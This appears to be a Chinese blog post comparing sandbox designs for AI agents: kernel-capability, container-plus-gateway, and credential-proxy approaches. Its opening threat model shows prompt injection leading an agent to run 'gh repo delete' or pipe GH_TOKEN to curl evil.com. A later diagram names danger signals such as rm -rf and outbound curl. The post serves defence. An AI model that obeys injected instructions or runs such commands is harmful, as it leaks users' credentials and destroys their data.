# 聊聊 Agent 的沙盒

> 最近看了一圈各种 claw / Agent 框架，越看越觉得：真正决定"能不能放心把事交给它做"的，不是模型有多强，而是沙盒给不给力。

> 注：本文里的 **claw** 指 openclaw / ironclaw / zeptoclaw 这一系生态的简称，不是某个具体项目。

---

## 为什么这件事突然变得要紧

举个最朴素的例子：你给 Agent 一个 `GH_TOKEN` 让它去看 issue、拉 PR、读代码。正常情况下啥事没有。但 Agent 在工作过程中会读各种东西——网页、README、issue body、爬下来的文档、你贴给它的日志——只要其中任何一处塞了一段 **prompt injection**，下一步可能就是：

```text
[Agent] --(读 GH_TOKEN)--> [shell] --(gh repo delete xxx)--> [GitHub]
                                       │
                                       └── 或者 echo $GH_TOKEN | curl evil.com
```

模型本身分辨不出这种"指令"和"普通文本"的差别，它的工作就是按指令执行。

所以你能不能放心让 Agent 跑，本质不是模型能力问题，是**它的爪子伸到哪里、伸出去能不能被拦下来**。这就是沙盒要回答的问题。

---

## 沙盒的三种气质

我自己的感觉是，目前的沙盒大概可以分成三类，背后对应三种工程哲学。

### 1. 轻沙盒：临时工位

代表是 [nono](https://github.com/always-further/nono) 这类方案。它不起容器，而是直接拿内核的 capability 接口（Linux Landlock / macOS Seatbelt）给 Agent 进程"画一道线"：能读哪些目录、能写哪些目录、能不能联网——这些一次性、不可逆地刻在内核里，子进程也继承。

```text
Host OS
  └── Agent process    <- nono 启动后，再想越界就被内核拒
        can_read:   /workspace, /tmp
        can_write:  /workspace
        network:    allowlist only
```

- **优点**：起得快、交互顺、成本几乎为零，开发本机直接能跑，适合日常小任务。
- **缺点**：边界没那么硬，依赖宿主内核能力是否齐全；碰到复杂依赖、长流程，或者稍微脏一点的系统操作时，容易暴露出不稳定。

### 2. 重沙盒：独立办公室

代表是 [NVIDIA/OpenShell](https://github.com/NVIDIA/OpenShell) / 容器化这一类。每个 Agent 跑在自己的 Docker 容器里，出网走一个 L7 网关代理，按 YAML 策略匹配 method + path 决定放不放行：

```text
┌─────────────────────────────────────┐
│  Sandbox Container (per agent)      │
│   claude / codex / opencode / ...   │
│   python  node  git  gh             │
└──────────────┬──────────────────────┘
               │ HTTP egress
               ▼
       ┌───────────────┐
       │  L7 Gateway   │  YAML policy:
       │               │   GET  /repos/*     ✓
       │               │   POST /repos/*     ✗
       └───────┬───────┘   DELETE /**        ✗
               ▼
            Internet
```

- **优点**：边界硬，出问题容易收口；镜像可复用、环境一致；适合跑脚本、动文件、跨 Agent 并行。
- **缺点**：启动慢、配置多、调试成本高，用户一旦多起来，本地体验容易变钝。

### 3. 专门化沙盒：限定场景，全方位收紧

它们不追求什么都能做，而是盯着某一类具体风险把权限收死。最典型的打法是把"凭据"和"执行"彻底拆开。

举 claw 生态里的 [claw-wrap](https://github.com/dedene/claw-wrap) 这个例子，它的思路很激进：**密钥永远不进沙盒**。

```text
┌────────────── Sandbox ──────────────┐
│  Agent: gh repo list                │
│            │                        │
│            ▼                        │
│  /usr/local/bin/gh  (symlink)       │
│   == claw-wrap client               │
└────────────┼────────────────────────┘
             │ Unix socket (HMAC + ts)
             ▼
┌──────────── Host process ───────────┐
│  claw-wrap daemon                   │
│   1. verify HMAC + timestamp        │
│   2. blocklist: `repo delete` -> X  │
│   3. inject GH_TOKEN into env       │
│   4. spawn real gh, stream stdout   │
│                                     │
│  ! token never leaves the daemon    │
└─────────────────────────────────────┘
```

Agent 调用 `gh` 看似一切如常，实际是被符号链接劫持到了 daemon。daemon 在沙盒外完成校验、注入凭据、执行真命令、流回输出。哪怕沙盒被 prompt injection 完全攻破，token 也带不出去——因为它压根不在沙盒里。

这就是"专门化"的典型打法：**与其把一个沙盒做大做全，不如把每一类风险用专门的小组件兜住**。我觉得这条路最像现在 claw 生态往前走的方向：不是让 Agent 变万能，而是让它在限定范围里靠谱。

---

## 三类放在一起对比

```text
                轻沙盒          重沙盒          专门化
              (nono 类)     (OpenShell 类)    (claw-wrap 类)
              ─────────     ─────────────    ──────────────
启动成本       秒级           十秒~分钟         秒级
隔离强度       中             强                按风险点逐一加固
维护复杂度     低             高               中（每加一类风险加一个组件）
适合场景       本地、低风险    生产、高风险      关键资产保护（凭据/网络/数据）
被打穿后果     可能逃逸到主机  容器边界兜底      关键资产仍然安全
```

很多人把这三类当成"二选一"，其实不是——它们解决的是不同维度的问题。

---

## 沙盒已经从配件变成了底座

结合这两天的[日报](https://github.com/gsscsd/big_model_radar/issues/87)看，很多项目其实都在往专门化方向靠。大家一边想要更强的执行能力，一边又被安全和稳定性反复教育。

说白了，沙盒在 claw 生态里的地位，已经不是"可选配件"，而是底座。没有它，Agent 只能演示；有了它，才有机会真的上手干活。

---

## 我的判断：混合模式

直接说结论：

- 轻沙盒适合快跑和低风险场景。
- 重沙盒适合生产和高风险动作。
- 真正好用的方案，最后大概率会落到 **默认轻、关键步骤自动升格到重** 的混合模式：

```text
  读代码 / 跑测试 / 改本地文件          →  轻沙盒 (nono)
              │
              │  触发"危险动作"信号
              │  (rm -rf / 写凭据 / curl 外网 / DELETE *)
              ▼
  临时容器 + 凭据代理转发                →  重沙盒 (OpenShell + claw-wrap)
              │
              │  动作完成 / 失败回滚
              ▼
  销毁容器，回到轻态
```

模型自己并不真的理解什么叫"危险"，但**运行时**理解。把判断推回到运行时，让沙盒决定何时升格——这是当下能落地的、最现实的折中。

现在大家争的不是"要不要沙盒"，而是"沙盒要多硬、在哪一步硬、硬到什么程度"。这才是决定 Agent 能不能真的进日常工作的关键。

---

## 延伸阅读

- [nono](https://github.com/always-further/nono) — capability-based 多路复用沙盒，Landlock / Seatbelt 内核级隔离，主打 "agent-first"。
- [NVIDIA/OpenShell](https://github.com/NVIDIA/OpenShell) — 基于容器的 agent runtime，YAML 策略 + L7 代理。
- [claw-wrap](https://github.com/dedene/claw-wrap) — claw 生态里的凭据代理，让密钥永远不进沙盒。
